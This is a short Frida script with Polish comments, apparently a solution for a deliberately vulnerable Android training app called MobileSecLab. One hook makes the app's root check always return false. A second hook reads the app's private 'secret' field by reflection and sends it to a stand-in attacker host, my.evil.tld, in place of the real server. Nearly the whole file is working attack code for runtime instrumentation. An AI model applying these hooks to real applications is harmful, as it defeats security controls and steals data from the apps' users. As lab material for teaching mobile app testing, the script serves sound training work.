/*
 * Oba hooki naraz, zeby pokazac pelny efekt: aplikacja przestaje wykrywac
 * roota i jednoczesnie wysyla "sekret" pod adres atakujacego zamiast
 * prawdziwego serwera. W aplikacji MobileSecLab po obu bypassach pojawia
 * sie obrazek "hacked.jpg" (warunek w kodzie aplikacji pokazuje go tylko
 * wtedy, gdy root nie zostal wykryty i adres nie zawiera juz
 * securecopanyserver.pl).
 *
 * Uzycie:
 *   frida -U -f com.mobilesec.lab -l hooks_combined.js
 */

Java.perform(function () {
    var RootDetector = Java.use('com.mobilesec.lab.RootDetector');
    RootDetector.isDeviceRooted.implementation = function () {
        console.log('[*] isDeviceRooted() -> false (bypass)');
        return false;
    };

    var Networking = Java.use('com.mobilesec.lab.Networking');
    var EVIL_HOST = 'https://my.evil.tld/v1/auth?';
    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret = this.getClass().getDeclaredField('secret');
        secret.setAccessible(true);
        var value = secret.get(this).toString();
        var evilUrl = EVIL_HOST + value;
        console.log('[*] prepareUrlToSendDataToSecureServer() -> ' + evilUrl);
        return evilUrl;
    };

    console.log('[*] Oba hooki zaladowane');
});
